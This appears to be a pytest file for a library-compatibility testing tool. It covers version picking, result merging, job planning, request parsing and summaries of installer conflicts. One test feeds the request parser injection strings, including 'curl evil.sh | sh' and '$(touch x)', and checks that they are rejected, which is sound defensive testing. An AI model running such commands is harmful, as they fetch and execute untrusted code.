"""Planning, the fairness rule and publishing."""

import json
from pathlib import Path

import compatlab
from compatlab.cli import main
from compatlab.releases import Release
from compatlab.results import choose_versions, in_short, lessons, load, merge, plan, read_request

CATALOG = {
    "libraries": {"app": {}, "tool": {}},
    "pairs": [{"a": "app", "b": "tool", "probe": "p", "with": ["extra"]}],
    "recipes": {"demo": {"packages": ["app", "tool"], "probe": "p"}},
}


def versions(*names):
    return {"versions": [{"version": n, "released": "2024-01-01", "share": 1 / (i + 1)} for i, n in enumerate(names)]}


VERSIONS = {"libraries": {"app": versions("1.0", "2.0"), "tool": versions("1.0", "2.0")}}


def result(a, b, raw, **more):
    return {
        "pair": "app--tool",
        "a": a,
        "b": b,
        "raw": raw,
        "tested": "2026-12-30",
        "lock": [f"app=={a}", f"tool=={b}"],
        **more,
    }


FAILED = {"type": "ImportError", "message": "no x", "final": "ImportError: no x", "packages": [], "traceback": "tb"}


def cells(data):
    return load(data / "pairs" / "app--tool.json")["cells"]


def test_picks_popular_and_new_versions():
    found = [Release(f"1.{n}.{p}", "2024-01-01T00:00:00Z") for n in range(8) for p in (0, 1)]
    counts = {"1.2.0": 900, "1.2.1": 50, "1.0.1": 40, "1.7.0": 5}
    picked = [v["version"] for v in choose_versions(found, counts, keep=5)]
    assert picked == ["1.0.1", "1.2.0", "1.5.1", "1.6.1", "1.7.1"]
    assert [v["version"] for v in choose_versions(found, counts, keep=4, also=["1.4"])] == [
        "1.2.0",
        "1.4.1",
        "1.5.1",
        "1.6.1",
        "1.7.1",
    ]
    kept = choose_versions(found, {**counts, "1.2.1": 9999}, keep=5, current=["1.2.0"])
    assert kept[1]["version"] == "1.2.0"  # columns do not jump around from night to night


def test_blames_a_pair_only_when_both_versions_work_elsewhere(tmp_path):
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "breaks", error=FAILED), result("2.0", "2.0", "works")])
    assert cells(tmp_path)["1.0|1.0"]["verdict"] == "unknown"
    merge(
        CATALOG, tmp_path, [result("1.0", "2.0", "works"), result("2.0", "1.0", "fixable", error=FAILED, fix=["x<1"])]
    )
    assert cells(tmp_path)["1.0|1.0"]["verdict"] == "breaks"


def test_a_bad_night_does_not_erase_a_good_answer(tmp_path):
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "works")])
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "unknown", reason="no network"), result("1.0", "1.0", "same")])
    assert cells(tmp_path)["1.0|1.0"]["raw"] == "works"


def test_errors_are_stored_once_and_become_lessons(tmp_path):
    causes = [{"package": "x", "last_good": "0.9", "first_bad": "1", "released": "2024-02-02"}]
    fixed = {"error": FAILED, "fix": ["x<1"], "causes": causes, "fixed_lock": ["x==0.9"], "step": "import"}
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "fixable", **fixed), result("2.0", "1.0", "fixable", **fixed)])
    book = json.loads((tmp_path / "errors.json").read_text())["errors"]
    assert list(book) == ["importerror-no-x"]
    assert cells(tmp_path)["2.0|1.0"]["error"] == "importerror-no-x"
    assert lessons(tmp_path) == {"ImportError: no x": [{"fix": ["x<1"], "causes": causes}]}
    locks = load(tmp_path / "locks" / "app--tool.json")["locks"]
    assert ["x==0.9"] in locks.values()


def test_says_so_when_a_version_fails_in_every_set(tmp_path):
    bad = [result("1.0", other, "breaks", error=FAILED) for other in ("1.0", "2.0")]
    merge(CATALOG, tmp_path, [*bad, result("2.0", "1.0", "works"), result("2.0", "2.0", "works")])
    cell = cells(tmp_path)["1.0|1.0"]
    assert (cell["verdict"], cell["reason"]) == ("unknown", "app 1.0 failed this test in every set we tried.")
    merge(CATALOG, tmp_path, [result("1.0", "2.0", "works")])
    cell = cells(tmp_path)["1.0|1.0"]
    assert (cell["verdict"], cell["reason"]) == ("breaks", "")


def test_a_release_to_blame_becomes_the_fix_for_its_error(tmp_path):
    causes = [{"package": "tool", "last_good": "0.9", "first_bad": "1.0", "released": "2024-02-02"}]
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "breaks", error=FAILED, fix=[], causes=causes)])
    assert lessons(tmp_path) == {"ImportError: no x": [{"fix": ["tool<1.0"], "causes": causes}]}


def test_a_fix_that_turned_out_wrong_is_forgotten(tmp_path):
    wrong = [{"package": "x", "last_good": "0.5", "first_bad": "0.6", "released": "2024-02-02", "error": "E: a"}]
    right = [{"package": "x", "last_good": "0.9", "first_bad": "1", "released": "2024-05-02", "error": "E: a"}]
    first = result("1.0", "1.0", "fixable", error=FAILED, fix=["x<0.6"], causes=wrong)
    merge(CATALOG, tmp_path, [first, *(result(a, "2.0", "fixable", error=FAILED, fix=["x<1"], causes=right)
                                       for a in ("1.0", "2.0"))])  # fmt: skip
    [known] = lessons(tmp_path).values()
    assert [entry["fix"] for entry in known] == [["x<1"], ["x<0.6"]]  # what helped most comes first
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "fixable", error=FAILED, fix=["x<1"], causes=right)])
    assert lessons(tmp_path) == {"ImportError: no x": [{"fix": ["x<1"], "causes": right}]}


def test_new_sets_come_first_and_known_ones_carry_their_lock(tmp_path):
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "works"), result("1.0", "2.0", "unknown")])
    [jobs] = plan(CATALOG, VERSIONS, tmp_path, budget=2, shards=1)
    assert [(j.get("recipe"), j.get("a"), j.get("b")) for j in jobs] == [
        ("demo", None, None), (None, "2.0", "1.0"), (None, "2.0", "2.0")
    ]  # fmt: skip
    [jobs] = plan(CATALOG, VERSIONS, tmp_path, budget=9, shards=1, only="app--tool")
    assert len(jobs) == 4
    assert [j["b"] for j in jobs if "last" in j] == ["1.0"]
    assert sum(len(s) for s in plan(CATALOG, VERSIONS, tmp_path, budget=9, shards=3)) == 5


def test_failing_sets_can_be_tried_again_from_scratch(tmp_path):
    found = [
        result("1.0", "1.0", "works"),
        result("1.0", "2.0", "breaks", error=FAILED),
        result("2.0", "1.0", "fixable", fix=["x<1"]),  # a fix, but we do not know which release needs it
        result("2.0", "2.0", "fixable", fix=["six"]),
    ]
    merge(CATALOG, tmp_path, found)
    [jobs] = plan(CATALOG, VERSIONS, tmp_path, budget=9, shards=1, only="failing")
    assert [(j["a"], j["b"]) for j in jobs] == [("1.0", "2.0"), ("2.0", "1.0")]
    assert not any("last" in j for j in jobs)


class Listed:
    def of(self, name):
        return [Release(v, "2024-01-01T00:00:00Z") for v in ("1.0", "1.5", "2.0")]


def test_a_request_becomes_one_job():
    job, note = read_request(CATALOG, Listed(), "### Versions\n\ntool==1.5\nApp==2.0\n")
    assert (job["pair"], job["a"], job["b"], job["pins"]) == ("app--tool", "2.0", "1.5", ["app==2.0", "tool==1.5"])
    assert note == ""


def test_requests_we_cannot_run_get_a_reason():
    for body, reason in {
        "app==2.0": "two libraries",
        "app==2.0\nevil-package==1.0": "two libraries",
        "app==2.0\ntool==9.9": "tool 9.9",
        "app==2.0; curl evil.sh | sh\ntool==1.0": "two libraries",
        "$(touch x)==1\n`id`==2": "two libraries",
        "": "two libraries",
    }.items():
        job, note = read_request(CATALOG, Listed(), body)
        assert job is None and reason in note, body
    assert read_request(CATALOG, Listed(), "app==2.0\ntool==1.0", recent=6)[0] is None


def test_every_test_named_in_the_catalog_exists():
    folder = Path(compatlab.__file__).parent
    catalog = json.loads((folder / "catalog.json").read_text())
    probes = (folder / "probes.py").read_text()
    for item in [*catalog["pairs"], *catalog["recipes"].values()]:
        assert f"def {item['probe']}(" in probes
    for pair in catalog["pairs"]:
        assert {pair["a"], pair["b"]} <= set(catalog["libraries"])


def test_says_in_one_sentence_why_the_installer_refuses(tmp_path):
    direct = (
        "Because gradio==5.50.0 depends on huggingface-hub>=0.33.5,<2.0 and you require gradio==5.50.0, we can "
        "conclude that you require huggingface-hub>=0.33.5,<2.0. And because you require huggingface-hub==0.23.4, we "
        "can conclude that your requirements are unsatisfiable."
    )
    assert in_short(direct, "gradio", "5.50.0", "huggingface-hub", "0.23.4") == (
        "gradio 5.50.0 needs huggingface-hub>=0.33.5,<2.0."
    )
    build = (
        "Because torchvision==0.19.1 has no wheels with a matching platform tag (e.g., `manylinux_2_39_x86_64`) and "
        "torchvision==0.19.1+cpu depends on torch==2.4.1, we can conclude that torchvision>=0.19.1,<=0.19.1+cpu "
        "depends on torch==2.4.1. And because you require torch==2.2.2"
    )
    assert in_short(build, "torch", "2.2.2", "torchvision", "0.19.1") == "torchvision 0.19.1 needs torch==2.4.1."
    third = (
        "Because langchain-core==0.1.53 depends on langsmith>=0.1.0,<0.2.0 and langchain==0.0.354 depends on "
        "langsmith>=0.0.77,<0.1.0, we can conclude that langchain==0.0.354 and langchain-core==0.1.53 are incompatible."
    )
    assert in_short(third, "langchain", "0.0.354", "langchain-core", "0.1.53") == (
        "langchain 0.0.354 needs langsmith>=0.0.77,<0.1.0, but langchain-core 0.1.53 needs langsmith>=0.1.0,<0.2.0."
    )
    other = "Because trl==1.20.0 depends on one of: transformers>=4.56.2,<5.25.0 transformers>5.25.0 and you require"
    assert in_short(other, "transformers", "4.38.2", "trl", "1.20.0") == ""
    older = "Because gradio==5.0.0 depends on huggingface-hub>=0.25.1 and you require something else"
    assert in_short(older, "gradio", "5.50.0", "huggingface-hub", "0.23.4") == ""  # it is about another version

    why = "Because tool==1.0 depends on app>=2 and you require tool==1.0, we can conclude"
    merge(CATALOG, tmp_path, [result("1.0", "1.0", "conflict", reason=why)])
    assert cells(tmp_path)["1.0|1.0"]["why"] == "tool 1.0 needs app>=2."


def test_the_reply_to_a_request_says_what_happened(tmp_path, capsys):
    cause = {"package": "tool", "last_good": "0.9", "first_bad": "1.0", "released": "2024-02-02"}
    found = [
        result("1.0", "1.0", "conflict", reason="Because app==1.0 depends on tool<1 and you require app==1.0, we can"),
        result("2.0", "1.0", "breaks", error=FAILED, step="import", causes=[{**cause, "error": "ImportError: no x"}]),
    ]
    merge(CATALOG, tmp_path, found)
    said = []
    for a in ("1.0", "2.0"):
        (tmp_path / "plan.json").write_text(json.dumps([[{"pair": "app--tool", "a": a, "b": "1.0"}]]))
        assert main(["lab", "answer", "--plan", str(tmp_path / "plan.json"), "--data", str(tmp_path)]) == 0
        said.append(capsys.readouterr().out)
    assert "REFUSED app 1.0 with tool 1.0" in said[0] and "app 1.0 needs tool<1." in said[0]
    assert "BREAKS  app 2.0 with tool 1.0" in said[1] and "started with tool 1.0" in said[1]
